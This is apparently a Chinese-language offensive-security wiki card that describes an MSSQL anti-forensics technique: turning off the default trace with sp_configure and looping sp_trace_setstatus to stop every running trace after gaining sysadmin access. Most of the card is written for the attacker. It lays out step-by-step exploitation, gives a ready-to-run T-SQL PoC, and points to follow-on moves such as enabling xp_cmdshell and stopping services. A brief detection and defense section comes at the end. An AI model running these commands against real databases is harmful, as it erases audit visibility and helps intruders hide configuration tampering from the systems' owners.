---
id: web-generic-sqli-mssql-default-trace-disable-sp-trace-setstatus
title: MSSQL 痕迹抑制：sp_configure 关掉 default trace enabled 后，用 fn_trace_getinfo(default) 取 max(traceid) 循环 sp_trace_setstatus @i,0 停止全部 trace
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-default-trace-disable-sp-trace-setstatus-evasion
tags:
- sqli
- mssql
- sql-server
- defense-evasion
- trace
- sp-configure
- t-sql
- anti-forensics
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1470
  verified_at: '2026-12-21T13:14:45+08:00'
  notes: 已对照原文及 img06 核对：sp_configure show advanced options/default trace enabled 与 fn_trace_getinfo(default) 循环 sp_trace_setstatus @i,0 的 T-SQL 逐字一致；原文未给受影响版本，未设 affected_versions。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-default-trace-disable-sp-trace-setstatus/
draft: false
kb_aliases:
- 关闭 default trace
- sp_trace_setstatus 停止 trace
- fn_trace_getinfo 枚举 trace
- MSSQL 默认跟踪 关闭
- MSSQL 清除跟踪
- 配置变更不留痕
---

## 一句话结论

拿到 MSSQL sysadmin 级 T-SQL 执行后，攻击者可先开 `show advanced options` 再把 `default trace enabled` 置 0，然后用 `::fn_trace_getinfo(default)` 取 `max(traceid)` 并循环 `sp_trace_setstatus @i,0` 停掉所有正在运行的 trace——默认跟踪会持续记录与配置选项相关的行为及其变更（例如开启 xp_cmdshell/OLE 自动化），关掉后后续的配置篡改与攻击动作不再被默认跟踪留下记录。

## 原理

- **默认跟踪（default trace）**：SQL Server 默认开启的轻量级跟踪，记录配置选项变更（`sp_configure` 等）及部分 DDL/安全事件；对应 `sys.configurations` 中的 `default trace enabled`，在 `fn_trace_getinfo(default)` 中以 `default` 指代。
- **关闭配置**：
  ```sql
  exec sp_configure 'show advanced options',1;
  reconfigure;
  exec sp_configure 'default trace enabled',0;
  reconfigure;
  ```
  先打开 `show advanced options` 才能设置 `default trace enabled`；`reconfigure` 使修改生效。
- **枚举并停止现存 trace**：
  ```sql
  declare @i int,@size int;
  set @i=1;
  select @size = max(traceid) from ::fn_trace_getinfo(default);
  while @i <= @size begin exec sp_trace_setstatus @i,0;
  set @i=@i+1;end;
  ```
  `::fn_trace_getinfo(default)` 返回当前所有 trace 的 traceid/属性；`sp_trace_setstatus @id,0` 停止指定 trace（0=stop，1=start，2=delete）。循环把 1..max(traceid) 的全部 trace 停掉。
- **攻击意图**：原文在「修改数据库安全配置以增加攻击面」一节描述——先关默认跟踪，让"启用高级选项、关闭默认跟踪"及其后的配置变更不被该跟踪记录；之后再关防火墙、启动 SQL Server 代理（见关联卡）或打开其它危险功能。
- **约束**：需要 sysadmin（或 `ALTER SETTINGS`/`ALTER TRACE` 等价权限）；已写入磁盘的既有 trace 文件不会因此消失，本手法只是让后续不再记录；原文未涉及删除旧文件。

## 触发条件

- 取得 MSSQL 高权限 SQL 执行（sysadmin 注入、弱口令、后台 SQL 执行面板等）。
- 默认跟踪处于开启状态，攻击者想隐藏后续配置变更（开启 xp_cmdshell、OLE 自动化、关闭审计等）。
- 未部署独立于默认跟踪的审计（SQL Server Audit、Extended Events、外部日志采集）。

## 利用步骤

1. 查看当前状态：`select * from sys.configurations where name='default trace enabled';`、`select * from ::fn_trace_getinfo(default);`
2. 开高级选项：`exec sp_configure 'show advanced options',1; reconfigure;`
3. 关默认跟踪：`exec sp_configure 'default trace enabled',0; reconfigure;`
4. 逐个停止现存 trace：取 `max(traceid)` 后循环 `exec sp_trace_setstatus @i,0;`
5. 执行后续配置篡改/攻击（如 `sp_configure 'xp_cmdshell',1`、OLE、`xp_servicecontrol` 停服务等）。
6. 需要时 `sp_configure 'default trace enabled',1; reconfigure;` 恢复（原文未述）。

## PoC

```sql
exec sp_configure 'show advanced options',1;
reconfigure;
exec sp_configure 'default trace enabled',0;
reconfigure;
declare @i int,@size int;
set @i=1;
select @size = max(traceid) from ::fn_trace_getinfo(default);
while @i <= @size begin exec sp_trace_setstatus @i,0;
set @i=@i+1;end;
```

（原文 img06 内容，`sp_trace_setstatus @i,0` 即停止 trace id=i。）

## 变体与关联

- 关联 `[[web-generic-sqli-mssql-xp-servicecontrol-sharedaccess-agent]]`：同节「修改安全配置」的另一手法（停 SharedAccess 关防火墙、启 SQLSERVERAGENT）。
- 关联 `[[web-generic-sqli-mssql-hex-encoded-tsql-exec-a-obfuscation]]`：hex 混淆编码的 T-SQL 动态执行，常与配置篡改配合。
- 关联 `[[web-generic-sqli-mssql-agent-job-cmdexec-ftp-download]]`：后续经 SQL Agent 作业执行命令。
- 变体：`sp_trace_setstatus @id,2` 删除 trace 定义（需先 stop）；仅把 `default trace enabled` 保持 0 也可让配置变更不留记录；`fn_trace_geteventinfo`/`fn_trace_getfilterinfo` 可进一步枚举 trace 事件与过滤条件。
- 边界：SQL Server Audit、Extended Events 会话、Windows 事件日志/外部 SIEM 采集不受影响；权限不足（非 sysadmin / 无 ALTER TRACE）失败。

## 检测与防御

- 检测：监控 `sp_configure 'default trace enabled'`、`sp_trace_setstatus`、`fn_trace_getinfo` 的调用；检查 `sys.configurations` 中 `default trace enabled` 是否被改为 0、`show advanced options` 是否被开启；SQL Server errorlog 中 "Configuration option 'default trace enabled' changed"。
- 防御：限制 sysadmin 成员；审计放到攻击者触不到的位置（SQL Server Audit 写文件 + Windows 事件转发/外部 SIEM）；开启 Extended Events 采集 `sql_statement_completed`/`error_reported`；发现被关后及时重置 `default trace enabled=1` 并排查后续变更。
